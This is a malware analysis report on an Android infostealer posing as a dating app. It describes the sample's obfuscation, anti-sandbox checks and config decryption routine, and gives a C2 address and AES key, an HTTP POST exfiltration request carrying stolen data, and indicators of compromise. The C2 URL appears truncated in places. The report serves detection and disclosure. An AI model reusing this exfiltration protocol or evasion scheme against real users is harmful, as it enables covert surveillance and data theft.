# Threat Analysis Write-Up: Commercial Dex2C Android InfoStealer (`近遇.APK` / `i.app.applicationMain`)

![Threat Type](https://shields.io)
![Protection](https://shields.io)
![C2 Status](https://shields.io)

## 1. Executive Summary
In December 2026, a commercialized Android spyware/infostealer sample disguised as a local dating application (`近遇.APK`, package `CFc83d6Sw.OV1tz1EK.mVtn7sz0ms`) was analyzed. Unlike basic open-source packers, this sample employs **multi-layered evasion**, combining randomized package/library names, 14 fragmented DEX files, over 1,000 obfuscated asset resources, **Dex2C native virtualization**, hardware sensor anti-sandbox checks, and a custom stream-cipher configuration file (`OrangeSuper`).

Once installed and granted permissions, the malware silently harvests SMS messages, call logs, contacts, precise GPS coordinates, and real-time push notifications (via `NotificationListenerService`), encrypting the data with **AES-128-ECB** before exfiltrating it to an AWS EC2 Command-and-Control (C2) server in Tokyo (`http://52.195.168`).

---

## 2. Packer Architecture & Anti-Analysis Techniques

### 2.1 Polymorphic Naming & Dex2C Virtualization
* **Custom Application Entry:** Declares `i.app.applicationMain` with `public native void onCreate()`, offloading lifecycle initialization into native C++ libraries.
* **Randomized Native Libraries:** Ships full multi-architecture binaries (`arm64-v8a`, `armeabi-v7a`, `x86`, `x86_64`) with randomized filenames (`libP1358G.n9793bOk.so` and `libfP.T3g896bT.Eo88M1KO.so`).
* **Native Data Harvesting & Anti-Sandbox:** Symbol analysis of `libfP.T3g896bT.Eo88M1KO.so` revealed direct C++ usage of `android/database/Cursor` and `android/content/ContentResolver` to query device databases from native code, alongside `android/hardware/SensorManager` and `availableProcessors` to detect emulator/sandbox environments.

### 2.2 String Obfuscation & Custom Stream Cipher (`OrangeSuper`)
Decompilation of `activity.java` (`eventDispa`) uncovered XOR-encrypted `short[]` arrays (characteristic of NPManager string encryption) resolving to an encrypted asset file named `OrangeSuper`. The asset is decrypted at runtime via a 4-stage routine:
1. Strip all whitespace (`\s+`) from the hex-encoded file.
2. Parse pairs of hex characters into bytes.
3. Apply a rolling XOR and linear congruential subtraction: `((val ^ 109) - ((i * 7 + 19) & 255)) & 255`.
4. Reverse the entire resulting byte array and decode as `UTF-8`.

### 2.3 Decrypted C2 Configuration
Running a custom Python decryption script against `assets/OrangeSuper` recovered the exact plaintext C2 configuration:
```json
{"http://52.195.168"},{"DCM4ERIaivoPsTYw"},{"1"},{"1"},{"http://52.195.168"}
```
* **Primary & Fallback C2 URL (`main.ora`):** `http://52.195.168`
* **AES-128-ECB Encryption Key (`main.orb`):** `DCM4ERIaivoPsTYw`

---

## 3. Surveillance & Exfiltration Protocol
* **Notification Interception (`ContainerActivity`):** Extends `NotificationListenerService` to intercept incoming notifications (including banking OTPs and messaging apps), formatting them with custom delimiters (`[*~*]name:<app>[*=*]title:<title>[*.*]content:<text>[*+*]`) and timestamps locked to `Asia/Shanghai` (UTC+8).
* **HTTP POST Exfiltration:**
  ```http
  POST /api.php HTTP/1.1
  Host: 52.195.168.49
  Content-Type: application/x-www-form-urlencoded

  data=<AES_Timestamp>&bigtype=<AES_200>&type=<AES_8>&a=<AES_AndroidID>&b=<AES_Stolen_Payload>
  ```

---

## 4. Indicators of Compromise (IOCs)

| Indicator Type | Value | Description |
| :--- | :--- | :--- |
| **Sample SHA-256** | `35090183965d16e1621f645d2ae224b2eb2476f60c30a71b93b7f610f79c3580` | `近遇.APK` (`22,684,098` bytes) |
| **Package Name** | `CFc83d6Sw.OV1tz1EK.mVtn7sz0ms` | Randomized 3-segment package ID |
| **C2 Endpoint** | `http://52.195.168` | Active HTTP POST exfiltration server |
| **C2 IP / ASN** | `52.195.168.49` (`AMAZON-NRT`, `52.194.0.0/15`) | AWS EC2 Tokyo Region (`ap-northeast-1`) |
| **AES-128-ECB Key** | `DCM4ERIaivoPsTYw` | Hardcoded payload encryption key |
| **Cert Subject** | `CN=FbDb1796398988445, O=ZWg81796398988445` | Randomized self-signed certificate |

---

## 5. Detection (YARA Rule)
Custom YARA rules are available in [`Android_TrojanSpy_iApp_OrangeSuper.yar`](./Android_TrojanSpy_iApp_OrangeSuper.yar).

```bash
yara -s Android_TrojanSpy_iApp_OrangeSuper.yar target_sample.apk
```
